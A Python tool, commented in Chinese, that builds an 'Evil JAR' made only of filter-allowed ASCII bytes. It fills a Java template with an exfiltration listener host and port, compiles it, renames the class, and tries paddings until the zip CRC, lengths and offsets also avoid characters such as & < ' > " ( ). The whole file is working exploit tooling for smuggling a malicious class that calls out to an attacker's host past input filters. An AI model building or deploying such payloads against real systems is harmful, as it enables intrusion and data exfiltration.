#!/usr/bin/env python3
"""生成只含允许 ASCII 字节的 Evil JAR。

每次压缩放到子进程里，带超时；某个 padding 让受限压缩退化时直接跳过，
避免整条循环卡死。
"""
import argparse
import multiprocessing
import os
import struct
import subprocess
import sys
import zlib

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
from compress import ASCIICompressor, wrap_jar, isAllowBytes  # noqa: E402
from patch_class import patch_utf8_constant  # noqa: E402

DISALLOWED = {38, 60, 39, 62, 34, 40, 41}  # & < ' > " ( )
ALLOW = [b for b in range(128) if b not in DISALLOWED]


def _compress_worker(raw, queue):
    try:
        comp = bytes(ASCIICompressor(bytearray(ALLOW)).compress(bytearray(raw))[0])
        queue.put(("ok", comp))
    except Exception as e:  # noqa: BLE001
        queue.put(("err", repr(e)))


def compress_with_timeout(raw, timeout):
    queue = multiprocessing.Queue()
    proc = multiprocessing.Process(target=_compress_worker, args=(raw, queue))
    proc.start()
    proc.join(timeout)
    if proc.is_alive():
        proc.terminate()
        proc.join()
        return None
    try:
        status, value = queue.get_nowait()
    except Exception:  # noqa: BLE001
        return None
    return value if status == "ok" else None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True, help="外带监听地址")
    ap.add_argument("--port", type=int, required=True, help="外带监听端口")
    ap.add_argument("--url", required=True, help="类的完整名称")
    ap.add_argument("--template", default=os.path.join(HERE, "Evil.java.tpl"))
    ap.add_argument("--entry", default="Evil.class")
    ap.add_argument("--work", default=os.path.join(HERE, "payload-build"))
    ap.add_argument("--out", required=True)
    ap.add_argument("--max-padding", type=int, default=2000)
    ap.add_argument("--compress-timeout", type=float, default=3.0)
    args = ap.parse_args()

    os.makedirs(args.work, exist_ok=True)
    tpl = open(args.template, encoding="utf-8").read()
    src = os.path.join(args.work, "Evil.java")
    class_file = os.path.join(args.work, "Evil.class")

    for n in range(1, args.max_padding + 1):
        code = (tpl.replace("{HOST}", args.host)
                   .replace("{PORT}", str(args.port))
                   .replace("{PADDING}", "A" * n))
        open(src, "w", encoding="utf-8").write(code)
        subprocess.check_call(["javac", "-encoding", "UTF-8", "-g:none",
                               "-d", args.work, src])
        raw = patch_utf8_constant(open(class_file, "rb").read(), b"Evil", args.url.encode())
        comp = compress_with_timeout(raw, args.compress_timeout)
        if comp is None:
            print("- padding", n, "compress timeout, skip")
            continue

        crc = struct.pack("<L", zlib.crc32(raw) & 0xFFFFFFFF)
        raw_len = struct.pack("<L", len(raw) & 0xFFFFFFFF)
        comp_len = struct.pack("<L", len(comp) & 0xFFFFFFFF)
        cd_offset = struct.pack("<L", (len(comp) + len(args.entry) + 0x1E) & 0xFFFFFFFF)

        ok = all(isAllowBytes(x, ALLOW) for x in (crc, raw_len, comp_len, cd_offset))
        print(("+" if ok else "-"), "padding", n, "class", len(raw), "compressed", len(comp))

        if ok:
            jar = wrap_jar(raw, comp, args.entry.encode())
            if not isAllowBytes(jar, ALLOW):
                raise SystemExit("生成结果包含不允许的字节")
            with open(args.out, "wb") as f:
                f.write(jar)
            print("generated", args.out, "size", len(jar), "entry", args.entry)
            return

    raise SystemExit("在给定 padding 范围内没有找到可行解")


if __name__ == "__main__":
    multiprocessing.freeze_support()
    main()
